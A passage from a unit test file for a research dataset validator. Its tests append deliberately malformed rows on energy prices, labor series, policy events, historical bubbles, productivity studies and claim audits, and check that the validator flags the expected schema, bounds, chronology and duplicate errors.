        join(tmp, 'data', 'macro', 'macro-labor-series.jsonl'),
        `${[
          // Valid control row (must produce zero errors)
          JSON.stringify({
            obs_id: 'macro-p4aa-valid-ctrl',
            series_id: 'eia-861m-ctrl-test',
            provider_id: 'iea-eia-energy',
            country_iso2: 'US',
            region_or_segment: 'TX',
            metric_name: 'industrial_electricity_price',
            period: '2025',
            period_granularity: 'annual',
            observation_kind: 'actual_final',
            value: 6.35,
            unit: 'cents_per_kwh',
            evidence_tier: 'E1_DISCLOSED_EXACT',
            notes: 'Valid control row for Pass 4aa.',
            source_id: 'src-doe-energy-lbnl-dc-report-2024'
          }),
          // #1 Duplicate composite tuple
          JSON.stringify({
            obs_id: 'macro-p4aa-bad-dup',
            series_id: 'eia-861m-ctrl-test',
            provider_id: 'iea-eia-energy',
            country_iso2: 'US',
            region_or_segment: 'TX',
            metric_name: 'industrial_electricity_price',
            period: '2025',
            period_granularity: 'annual',
            observation_kind: 'actual_final',
            value: 6.35,
            unit: 'cents_per_kwh',
            evidence_tier: 'E1_DISCLOSED_EXACT',
            notes: 'Duplicate tuple.',
            source_id: 'src-doe-energy-lbnl-dc-report-2024'
          }),
          // #2 Invalid unit for share_pct
          JSON.stringify({
            obs_id: 'macro-p4aa-bad-unit',
            series_id: 'iea-dc-share-test',
            provider_id: 'iea-eia-energy',
            country_iso2: 'GLOBAL',
            region_or_segment: 'global_base',
            metric_name: 'datacenter_electricity_share_pct',
            period: '2030',
            period_granularity: 'annual',
            observation_kind: 'projection_base',
            value: 3.0,
            unit: 'usd_per_mwh',
            source_id: 'src-doe-energy-lbnl-dc-report-2024'
          }),
          // #3 Out-of-bounds queue years (25 > 20) & share pct (105 > 100)
          JSON.stringify({
            obs_id: 'macro-p4aa-bad-queue-oob',
            series_id: 'lbnl-queue-oob',
            provider_id: 'lbnl-queued-up',
            country_iso2: 'US',
            region_or_segment: 'national',
            metric_name: 'grid_interconnection_queue_years',
            period: '2025',
            period_granularity: 'annual',
            observation_kind: 'actual_final',
            value: 25,
            unit: 'years',
            source_id: 'src-doe-energy-lbnl-dc-report-2024'
          }),
          JSON.stringify({
            obs_id: 'macro-p4aa-bad-pct-oob',
            series_id: 'iea-pct-oob',
            provider_id: 'iea-eia-energy',
            country_iso2: 'IE',
            region_or_segment: 'national',
            metric_name: 'datacenter_electricity_share_pct',
            period: '2025',
            period_granularity: 'annual',
            observation_kind: 'actual_final',
            value: 105,
            unit: 'percent',
            source_id: 'src-cso-ie-dc-electricity-2025'
          }),
          // #4 period vs period_granularity mismatch
          JSON.stringify({
            obs_id: 'macro-p4aa-bad-granularity',
            series_id: 'eia-gran-test',
            provider_id: 'iea-eia-energy',
            country_iso2: 'US',
            region_or_segment: 'VA',
            metric_name: 'commercial_electricity_price',
            period: '2026-YTD10',
            period_granularity: 'annual',
            observation_kind: 'actual_preliminary',
            value: 11.3,
            unit: 'cents_per_kwh',
            source_id: 'src-doe-energy-lbnl-dc-report-2024'
          }),
          // #5 ytd marked actual_final + future actual > 2026
          JSON.stringify({
            obs_id: 'macro-p4aa-bad-ytd-final',
            series_id: 'eia-ytd-final-test',
            provider_id: 'iea-eia-energy',
            country_iso2: 'US',
            region_or_segment: 'OH',
            metric_name: 'residential_electricity_price',
            period: '2026-YTD10',
            period_granularity: 'ytd',
            observation_kind: 'actual_final',
            value: 16.5,
            unit: 'cents_per_kwh',
            source_id: 'src-doe-energy-lbnl-dc-report-2024'
          }),
          JSON.stringify({
            obs_id: 'macro-p4aa-bad-future-actual',
            series_id: 'iea-future-actual-test',
            provider_id: 'iea-eia-energy',
            country_iso2: 'GLOBAL',
            region_or_segment: 'global_base',
            metric_name: 'datacenter_electricity_twh',
            period: '2030',
            period_granularity: 'annual',
            observation_kind: 'actual_final',
            value: 946,
            unit: 'twh',
            source_id: 'src-doe-energy-lbnl-dc-report-2024'
          }),
          // #6 Missing region_or_segment on energy-grid provider
          JSON.stringify({
            obs_id: 'macro-p4aa-bad-null-seg',
            series_id: 'eia-null-seg-test',
            provider_id: 'iea-eia-energy',
            country_iso2: 'US',
            region_or_segment: null,
            metric_name: 'electricity_retail_sales_twh',
            period: '2025',
            period_granularity: 'annual',
            observation_kind: 'actual_final',
            value: 1050,
            unit: 'twh',
            source_id: 'src-doe-energy-lbnl-dc-report-2024'
          })
        ].join('\n')}\n`
      )

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(rep.errors.some((e) => e.location.includes('macro-p4aa-valid-ctrl'))).toBe(false)
      expect(
        rep.errors.some(
          (e) => e.location.includes('macro-p4aa-bad-dup') && e.message.includes('duplicate macro_labor_series tuple')
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.location.includes('macro-p4aa-bad-unit') && e.message.includes('requires unit'))
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.location.includes('macro-p4aa-bad-queue-oob') && e.message.includes('[0.1, 20]'))
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.location.includes('macro-p4aa-bad-pct-oob') && e.message.includes('[0, 100]'))
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('macro-p4aa-bad-granularity') && e.message.includes('does not match period_granularity')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('macro-p4aa-bad-ytd-final') &&
            e.message.includes('forbids observation_kind="actual_final"')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('macro-p4aa-bad-future-actual') && e.message.includes('exceeds 2026 temporal ceiling')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('macro-p4aa-bad-null-seg') && e.message.includes('requires non-null region_or_segment')
        )
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Pass 4p P4.19 infrastructure guards enforce isolation, metadata, docket/posture, PPA sizing, sovereign fields, and facility dedupe', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-pass4p-p419-'))
    try {
      copyRepoToTmp(tmp)
      appendFileSync(
        join(tmp, 'data', 'macro', 'policy-social-events.jsonl'),
        `${[
          JSON.stringify({
            event_id: 'pse-p419-ctrl-valid-ppa',
            date: '2026-12-20',
            country_iso2: 'US',
            jurisdiction: 'Ohio / PJM',
            category: 'energy_ppa_deal',
            impact_direction: 'accelerating',
            docket_or_statute_id: 'TEST-PPA-CTRL-2026',
            legal_posture: 'commercial_agreement_or_mou',
            content_modality: 'infrastructure_non_ip',
            linked_org_ids: ['meta-ai', 'microsoft'],
            linked_facility_ids: ['dc-aws-berwick'],
            capacity_mw: 500,
            power_source_type: 'nuclear_existing_uprate',
            friction_domain: 'energy_supply_ppa',
            evidence_tier: 'E1_DISCLOSED_EXACT',
            summary: 'Valid control PPA row passing every P4.19 Pass 4p check.',
            source_id: 'src-epoch-data-centers-2026-12-26'
          }),
          JSON.stringify({
            event_id: 'pse-p419-bad-zoning',
            date: '2026-12-21',
            country_iso2: 'US',
            jurisdiction: 'Loudoun County, VA',
            category: 'zoning_moratorium',
            impact_direction: 'constraining',
            docket_or_statute_id: null,
            legal_posture: null,
            content_modality: 'books',
            bilateral_theater: 'us_china',
            hazard_class: 'drought_water_stress',
            linked_facility_ids: ['dc-google-arcola', 'dc-google-arcola'],
            friction_domain: 'not_applicable',
            evidence_tier: null,
            summary: 'Violates isolation, dedupe, friction_domain, evidence_tier, docket, and posture guards.',
            source_id: 'src-epoch-data-centers-2026-12-26'
          }),
          JSON.stringify({
            event_id: 'pse-p419-bad-tariff',
            date: '2026-12-22',
            country_iso2: 'US',
            jurisdiction: 'PJM',
            category: 'grid_tariff_ruling',
            impact_direction: 'constraining',
            docket_or_statute_id: null,
            legal_posture: null,
            content_modality: 'infrastructure_non_ip',
            friction_domain: 'residential_ratepayer_tariff',
            evidence_tier: 'E3_LEGAL_REGULATORY_RECORD',
            summary: 'Missing docket and posture on grid_tariff_ruling.',
            source_id: 'src-epoch-data-centers-2026-12-26'
          }),
          JSON.stringify({
            event_id: 'pse-p419-bad-ppa',
            date: '2026-12-23',
            country_iso2: 'US',
            jurisdiction: 'Pennsylvania',
            category: 'energy_ppa_deal',
            impact_direction: 'accelerating',
            docket_or_statute_id: 'TEST-BAD-PPA-2026',
            legal_posture: 'commercial_agreement_or_mou',
            content_modality: 'infrastructure_non_ip',
            linked_org_ids: ['amazon'],
            capacity_mw: 0,
            power_source_type: 'not_applicable',
            friction_domain: 'energy_supply_ppa',
            evidence_tier: 'E1_DISCLOSED_EXACT',
            summary: 'Missing second org, zero MW, and not_applicable power_source_type.',
            source_id: 'src-epoch-data-centers-2026-12-26'
          }),
          JSON.stringify({
            event_id: 'pse-p419-bad-sov-wrong-domain',
            date: '2026-12-24',
            country_iso2: 'US',
            jurisdiction: 'United States Federal',
            category: 'sovereign_subsidy',
            impact_direction: 'accelerating',
            legal_posture: null,
            content_modality: 'infrastructure_non_ip',
            friction_domain: 'zoning_land_use',
            evidence_tier: 'E2_DISCLOSED_QUALITATIVE',
            summary: 'Missing posture and wrong friction_domain for sovereign_subsidy.',
            source_id: 'src-epoch-data-centers-2026-12-26'
          }),
          JSON.stringify({
            event_id: 'pse-p419-bad-sov-unsized',
            date: '2026-12-25',
            country_iso2: 'EU',
            jurisdiction: 'European Union',
            category: 'sovereign_subsidy',
            impact_direction: 'accelerating',
            legal_posture: 'executive_order_or_strategy',
            content_modality: 'infrastructure_non_ip',
            friction_domain: 'sovereign_compute_subsidy',
            monetary_impact_usd_m: null,
            capacity_mw: null,
            evidence_tier: 'E2_DISCLOSED_QUALITATIVE',
            summary: 'sovereign_compute_subsidy missing both monetary_impact_usd_m and capacity_mw.',
            source_id: 'src-epoch-data-centers-2026-12-26'
          })
        ].join('\n')}\n`
      )

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(rep.errors.some((e) => e.location.includes('pse-p419-ctrl-valid-ppa'))).toBe(false)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('pse-p419-bad-zoning') &&
            e.message.includes('duplicate linked_facility_ids entry "dc-google-arcola"')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('pse-p419-bad-zoning') &&
            e.message.includes('protecting v_copyright_litigation_timeline')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('pse-p419-bad-zoning') && e.message.includes('bilateral_theater to null')
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.location.includes('pse-p419-bad-zoning') && e.message.includes('hazard_class to null'))
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('pse-p419-bad-zoning') && e.message.includes('non-null friction_domain')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('pse-p419-bad-zoning') && e.message.includes('non-null evidence_tier')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('pse-p419-bad-zoning') &&
            e.message.includes('zoning_moratorium events require non-null docket_or_statute_id')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('pse-p419-bad-tariff') &&
            e.message.includes('grid_tariff_ruling events require non-null docket_or_statute_id')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('pse-p419-bad-ppa') && e.message.includes('non-null power_source_type')
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.location.includes('pse-p419-bad-ppa') && e.message.includes('capacity_mw > 0'))
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('pse-p419-bad-ppa') && e.message.includes('at least 2 linked_org_ids')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('pse-p419-bad-sov-wrong-domain') && e.message.includes('non-null legal_posture')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('pse-p419-bad-sov-wrong-domain') &&
            e.message.includes('"sovereign_permitting_fast_track" or "sovereign_compute_subsidy"')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('pse-p419-bad-sov-unsized') &&
            e.message.includes('non-null monetary_impact_usd_m or capacity_mw')
        )
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Pass 4aa P4.20 and Pass 4k enforce quarterly regex, labor-share/CapEx units & bounds, fred-bls metadata, and sociology composite uniqueness', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-pass4aa-p420-'))
    try {
      copyRepoToTmp(tmp)
      appendFileSync(
        join(tmp, 'data', 'macro', 'macro-labor-series.jsonl'),
        `${[
          JSON.stringify({
            obs_id: 'macro-p420-ctrl-valid-q',
            series_id: 'TEST_A679_PCT',
            provider_id: 'fred-bls',
            country_iso2: 'US',
            region_or_segment: 'bea_ict_broad',
            metric_name: 'ict_capex_pct_gdp',
            period: '2026-Q3',
            period_granularity: 'quarterly',
            observation_kind: 'actual_final',
            value: 5.38,
            unit: 'percent',
            evidence_tier: 'E1_DISCLOSED_EXACT',
            source_id: 'src-fred-baa10y-2026'
          }),
          JSON.stringify({
            obs_id: 'macro-p420-bad-quarter',
            series_id: 'TEST_BAD_Q',
            provider_id: 'fred-bls',
            country_iso2: 'US',
            region_or_segment: 'bea_ict_broad',
            metric_name: 'ict_capex_pct_gdp',
            period: '2026-Q5',
            period_granularity: 'quarterly',
            observation_kind: 'actual_final',
            value: 5.38,
            unit: 'percent',
            evidence_tier: 'E1_DISCLOSED_EXACT',
            source_id: 'src-fred-baa10y-2026'
          }),
          JSON.stringify({
            obs_id: 'macro-p420-bad-labor-unit',
            series_id: 'TEST_BAD_LABOR',
            provider_id: 'fred-bls',
            country_iso2: 'US',
            region_or_segment: 'coe_share_of_gdp',
            metric_name: 'labor_share_gdp',
            period: '2026-Q3',
            period_granularity: 'quarterly',
            observation_kind: 'actual_final',
            value: 49.75,
            unit: 'usd_billions_saar',
            evidence_tier: 'E1_DISCLOSED_EXACT',
            source_id: 'src-fred-baa10y-2026'
          }),
          JSON.stringify({
            obs_id: 'macro-p420-bad-capex-oob',
            series_id: 'TEST_BAD_CAPEX_OOB',
            provider_id: 'fred-bls',
            country_iso2: 'US',
            region_or_segment: 'bea_ict_broad',
            metric_name: 'ict_capex_pct_gdp',
            period: '2026-Q3',
            period_granularity: 'quarterly',
            observation_kind: 'actual_final',
            value: 65,
            unit: 'percent',
            evidence_tier: 'E1_DISCLOSED_EXACT',
            source_id: 'src-fred-baa10y-2026'
          }),
          JSON.stringify({
            obs_id: 'macro-p420-missing-tier',
            series_id: 'TEST_NO_TIER',
            provider_id: 'fred-bls',
            country_iso2: 'US',
            region_or_segment: 'us_aggregate_u3',
            metric_name: 'unemployment_rate_u3_pct',
            period: '2026-10',
            period_granularity: 'monthly',
            observation_kind: 'actual_final',
            value: 4.0,
            unit: 'percent',
            evidence_tier: null,
            source_id: 'src-fred-baa10y-2026'
          })
        ].join('\n')}\n`
      )
      appendFileSync(
        join(tmp, 'data', 'geopolitics', 'sociology-indicators.jsonl'),
        `${[
          JSON.stringify({
            record_id: 'soc-p4k-dup-a',
            country_iso2: 'US',
            period: '2025',
            segment: 'bls_cps11b_age20_24_test_occ',
            metric_name: 'entry_level_white_collar_hiring_share_pct',
            value: 6.21,
            unit: 'percent',
            source_id: 'src-fred-baa10y-2026'
          }),
          JSON.stringify({
            record_id: 'soc-p4k-dup-b',
            country_iso2: 'US',
            period: '2025',
            segment: 'bls_cps11b_age20_24_test_occ',
            metric_name: 'entry_level_white_collar_hiring_share_pct',
            value: 6.21,
            unit: 'percent',
            source_id: 'src-fred-baa10y-2026'
          })
        ].join('\n')}\n`
      )

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(rep.errors.some((e) => e.location.includes('macro-p420-ctrl-valid-q'))).toBe(false)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('macro-p420-bad-quarter') && e.message.includes('does not match period_granularity')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('macro-p420-bad-labor-unit') &&
            e.message.includes('requires unit "percent" or "index_2017_100"')
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.location.includes('macro-p420-bad-capex-oob') && e.message.includes('outside (0, 50]'))
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('macro-p420-missing-tier') && e.message.includes('non-null evidence_tier')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('soc-p4k-dup-b') && e.message.includes('duplicate sociology_indicators tuple')
        )
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Pass 4aa P5.04 enforces comparative wage units, robot density bounds, ILO/WB modelled epistemic isolation, post-2026 estimate cap, and Ring 2B required metadata', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-pass4aa-p504-'))
    try {
      copyRepoToTmp(tmp)
      appendFileSync(
        join(tmp, 'data', 'macro', 'macro-labor-series.jsonl'),
        `${[
          JSON.stringify({
            obs_id: 'macro-p504-bad-wage-unit',
            series_id: 'TEST_MFG_WAGE',
            provider_id: 'labor-unemployment-comparative',
            country_iso2: 'US',
            region_or_segment: 'naics_31_33_manufacturing',
            metric_name: 'manufacturing_wage',
            period: '2025',
            period_granularity: 'annual',
            observation_kind: 'actual_final',
            value: 34.5,
            unit: 'percent',
            evidence_tier: 'E1_DISCLOSED_EXACT',
            source_id: 'src-fred-baa10y-2026'
          }),
          JSON.stringify({
            obs_id: 'macro-p504-bad-ilo-actual',
            series_id: 'ILO_MODEL_UNE_2EAP_YGE15',
            provider_id: 'ilostat',
            country_iso2: 'CN',
            region_or_segment: 'ilo_modelled_total_15plus',
            metric_name: 'unemployment_rate_u3_pct',
            period: '2025',
            period_granularity: 'annual',
            observation_kind: 'actual_final',
            value: 4.8,
            unit: 'percent',
            evidence_tier: 'E1_DISCLOSED_EXACT',
            source_id: 'src-fred-baa10y-2026'
          }),
          JSON.stringify({
            obs_id: 'macro-p504-bad-future-est',
            series_id: 'ILO_MODEL_UNE_2EAP_Y15_24',
            provider_id: 'ilostat',
            country_iso2: 'CN',
            region_or_segment: 'ilo_modelled_youth_15_24',
            metric_name: 'unemployment_rate_u3_pct',
            period: '2028',
            period_granularity: 'annual',
            observation_kind: 'estimate',
            value: 14.5,
            unit: 'percent',
            evidence_tier: 'E5_STRUCTURAL_ESTIMATE',
            source_id: 'src-fred-baa10y-2026'
          }),
          JSON.stringify({
            obs_id: 'macro-p504-bad-euro-meta',
            series_id: 'EUROSTAT_UNE_RT_M_TOTAL',
            provider_id: 'eurostat-labor',
            country_iso2: 'EU',
            region_or_segment: 'eurostat_total_u3',
            metric_name: 'unemployment_rate_u3_pct',
            period: '2025-01',
            period_granularity: 'monthly',
            observation_kind: null,
            value: 5.9,
            unit: 'percent',
            evidence_tier: null,
            source_id: 'src-fred-baa10y-2026'
          })
        ].join('\n')}\n`
      )
      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('macro-p504-bad-wage-unit') &&
            e.message.includes('manufacturing_wage') &&
            e.message.includes('usd_per_hour')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('macro-p504-bad-ilo-actual') &&
            e.message.includes('requires observation_kind in {estimate, projection_base}')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('macro-p504-bad-ilo-actual') &&
            e.message.includes('requires evidence_tier="E5_STRUCTURAL_ESTIMATE"')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('macro-p504-bad-future-est') && e.message.includes('exceeds 2026 temporal ceiling')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('macro-p504-bad-euro-meta') &&
            e.message.includes('provider "eurostat-labor" requires non-null observation_kind')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('macro-p504-bad-euro-meta') &&
            e.message.includes('provider "eurostat-labor" requires non-null evidence_tier')
        )
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Pass 4ab enforces historical_bubbles bounds, chronology, ongoing-vs-completed null invariants, CAPE ordering, and source hygiene', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-pass4ab-p422-'))
    try {
      copyRepoToTmp(tmp)
      const hbPath = join(tmp, 'data', 'registries', 'historical-bubbles.yaml')
      const orig = readFileSync(hbPath, 'utf-8')
      const extra = `
- id: test-p422-inverted-capex
  name: "Inverted CapEx"
  era_start_year: 1990
  peak_year: 1995
  trough_year: 1997
  peak_capex_pct_gdp_low: 3.0
  peak_capex_pct_gdp_high: 1.5
  asset_useful_life_years: 10
  asset_useful_life_years_low: 12
  asset_useful_life_years_high: 8
  buildout_to_productivity_lag_years: 5
  equity_drawdown_pct: 50
  debt_default_severity: moderate
  investor_patience_quarters: 12
  peak_shiller_cape: 25
  trough_shiller_cape: 30
  linked_long_wave_id: wave-5-ict-microprocessors
  red_flags_present: ["test"]
  post_crash_infra_survival_notes: "test"
  source_ids:
    - src-shiller-ie-data-2026
    - src-shiller-ie-data-2026

- id: test-p422-bad-ongoing
  name: "Bad Ongoing Cycle"
  era_start_year: 2022
  peak_year: 2026
  trough_year: null
  peak_capex_pct_gdp_low: 1.0
  peak_capex_pct_gdp_high: 2.0
  asset_useful_life_years: 4
  buildout_to_productivity_lag_years: null
  equity_drawdown_pct: null
  debt_default_severity: ongoing
  investor_patience_quarters: null
  linked_long_wave_id: wave-6-ai-biotech-energy
  red_flags_present: ["test"]
  post_crash_infra_survival_notes: "test"
  source_ids: []

- id: test-p422-bad-completed
  name: "Bad Completed Missing Patience"
  era_start_year: 2000
  peak_year: 2002
  trough_year: 2001
  peak_capex_pct_gdp_low: 1.0
  peak_capex_pct_gdp_high: 2.0
  asset_useful_life_years: 10
  buildout_to_productivity_lag_years: 8
  equity_drawdown_pct: 60
  debt_default_severity: low
  investor_patience_quarters: null
  linked_long_wave_id: null
  red_flags_present: ["test"]
  post_crash_infra_survival_notes: "test"
  source_ids:
    - src-shiller-ie-data-2026
`
      writeFileSync(hbPath, `${orig}\n${extra}`)
      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(
        rep.errors.some(
          (e) => e.location.includes('test-p422-inverted-capex') && e.message.includes('peak_capex_pct_gdp_low')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('test-p422-inverted-capex') && e.message.includes('asset_useful_life_years_low')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('test-p422-inverted-capex') && e.message.includes('trough_shiller_cape')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('test-p422-inverted-capex') && e.message.includes('duplicate source_id')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('test-p422-bad-ongoing') && e.message.includes('right-censored fields null')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('test-p422-bad-ongoing') && e.message.includes('at least one source_id')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('test-p422-bad-completed') &&
            e.message.includes('peak_year (2002) exceeds trough_year (2001)')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('test-p422-bad-completed') &&
            e.message.includes('requires non-null: investor_patience_quarters')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('test-p422-bad-completed') && e.message.includes('non-null linked_long_wave_id')
        )
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Pass 4ac enforces ecological ground-truth CI pairing/ordering, controlled-effect exclusivity, novelty completeness, non-legacy metadata, and chronology', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-pass4ac-p424-'))
    try {
      copyRepoToTmp(tmp)
      const rctPath = join(tmp, 'data', 'observations', 'real-world-rcts.jsonl')
      const orig = readFileSync(rctPath, 'utf-8').trimEnd()
      const base = {
        field_id: 'field/software-engineering',
        sample_size_n: 50,
        perceived_effect_pct: null,
        source_id: 'src-metr-oss-dev-rct-early-2025',
        caveats: 'Synthetic negative validator test.'
      }
      const badRows = [
        {
          ...base,
          study_id: 'study-test-unpaired-ci',
          title: 'Unpaired CI',
          study_type: 'rct_productivity',
          measured_effect_pct: 10,
          ci_low: 5,
          ci_high: null,
          published_at: '2025-01-01',
          study_design: 'rct_lab_controlled',
          domain_pillar: 'developer_software',
          novelty_tier: 'not_applicable',
          control_baseline: 'human_standard_tools',
          outcome_metric: 'speed',
          tool_or_model_evaluated: 'test',
          physical_or_clinical_verified: 'not_applicable',
          evidence_tier: 'E1_DISCLOSED_EXACT'
        },
        {
          ...base,
          study_id: 'study-test-inverted-ci',
          title: 'Inverted CI',
          study_type: 'rct_productivity',
          measured_effect_pct: 10,
          ci_low: 15,
          ci_high: 5,
          published_at: '2025-01-01',
          study_design: 'rct_lab_controlled',
          domain_pillar: 'developer_software',
          novelty_tier: 'not_applicable',
          control_baseline: 'human_standard_tools',
          outcome_metric: 'speed',
          tool_or_model_evaluated: 'test',
          physical_or_clinical_verified: 'not_applicable',
          evidence_tier: 'E1_DISCLOSED_EXACT'
        },
        {
          ...base,
          study_id: 'study-test-obs-effect',
          title: 'Observational With Effect',
          study_type: 'legal_study',
          measured_effect_pct: 17.5,
          ci_low: null,
          ci_high: null,
          published_at: '2025-01-01',
          study_design: 'observational_enterprise_audit',
          domain_pillar: 'legal_governance',
          novelty_tier: 'not_applicable',
          control_baseline: 'observational_no_control',
          outcome_metric: 'hallucination rate',
          tool_or_model_evaluated: 'test-rag',
          physical_or_clinical_verified: 'not_applicable',
          evidence_tier: 'E1_DISCLOSED_EXACT'
        },
        {
          ...base,
          study_id: 'study-test-disc-missing-tier',
          title: 'Discovery Missing Novelty',
          study_type: 'verified_scientific_discovery',
          measured_effect_pct: null,
          ci_low: null,
          ci_high: null,
          published_at: '2025-01-01',
          study_design: 'scientific_discovery_experimental',
          domain_pillar: 'scientific_discovery',
          novelty_tier: 'not_applicable',
          control_baseline: 'prior_sota_algorithm',
          outcome_metric: 'assay',
          tool_or_model_evaluated: 'test-bio',
          physical_or_clinical_verified: 'not_applicable',
          evidence_tier: 'E1_DISCLOSED_EXACT'
        },
        {
          ...base,
          study_id: 'study-test-nondisc-with-tier',
          title: 'Non Discovery With Novelty',
          study_type: 'enterprise_deployment',
          measured_effect_pct: 12,
          ci_low: 5,
          ci_high: 20,
          published_at: '2025-01-01',
          study_design: 'rct_field_experiment',
          domain_pillar: 'enterprise_knowledge_work',
          novelty_tier: 'tier3_wetlab_or_clinical_validated_artifact',
          control_baseline: 'human_standard_tools',
          outcome_metric: 'throughput',
          tool_or_model_evaluated: 'test-llm',
          physical_or_clinical_verified: 'not_applicable',
          evidence_tier: 'E1_DISCLOSED_EXACT'
        },
        {
          ...base,
          study_id: 'study-test-missing-meta-and-old',
          title: 'Missing Metadata And Pre 2017',
          study_type: 'rct_productivity',
          measured_effect_pct: null,
          ci_low: null,
          ci_high: null,
          published_at: '2016-12-31'
        }
      ]
      writeFileSync(rctPath, `${orig}\n${badRows.map((r) => JSON.stringify(r)).join('\n')}\n`)
      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(
        rep.errors.some(
          (e) => e.location.includes('study-test-unpaired-ci') && e.message.includes('unpaired confidence')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('study-test-inverted-ci') && e.message.includes('inverted confidence')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('study-test-obs-effect') && e.message.includes('observational_no_control')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('study-test-disc-missing-tier') && e.message.includes('non-null novelty_tier')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('study-test-disc-missing-tier') &&
            e.message.includes('non-null physical_or_clinical_verified')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('study-test-nondisc-with-tier') && e.message.includes('must set novelty_tier')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('study-test-missing-meta-and-old') && e.message.includes('outcome_metric')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('study-test-missing-meta-and-old') && e.message.includes('2017-01-01')
        )
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Pass 4ad enforces claim_audits model existence, hype_delta parity, resolved grounding/chronology, non-legacy completeness, epoch floor, and pending anchor', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-pass4ad-p425-'))
    try {
      copyRepoToTmp(tmp)
      const claimPath = join(tmp, 'data', 'audits', 'claim-audits.jsonl')
      const orig = readFileSync(claimPath, 'utf-8').trimEnd()
      const base = {
        issuer_org_id: 'openai',
        issuer_role: 'Frontier Lab System Card',
        published_at: '2025-04-16',
        claim_type: 'benchmark',
        claim_summary: 'Synthetic negative validator test claim for Pass 4ad coverage.',
        target_date: null,
        self_reported_value: null,
        independent_value: null,
        hype_delta: null,
        verification_status: 'verified',
        methodology_caveats: ['Synthetic negative test caveat.'],
        source_id: 'src-system-card-openai-o3-2025',
        audit_dimension: 'delta_hype_benchmark',
        metric_unit: 'pct_pp',
        linked_model_id: null,
        linked_benchmark_id: null,
        independent_source_id: 'src-arc-prize-v1-2026-12-21',
        evidence_tier: 'E1_DISCLOSED_EXACT',
        resolution_evaluated_at: '2026-12-21',
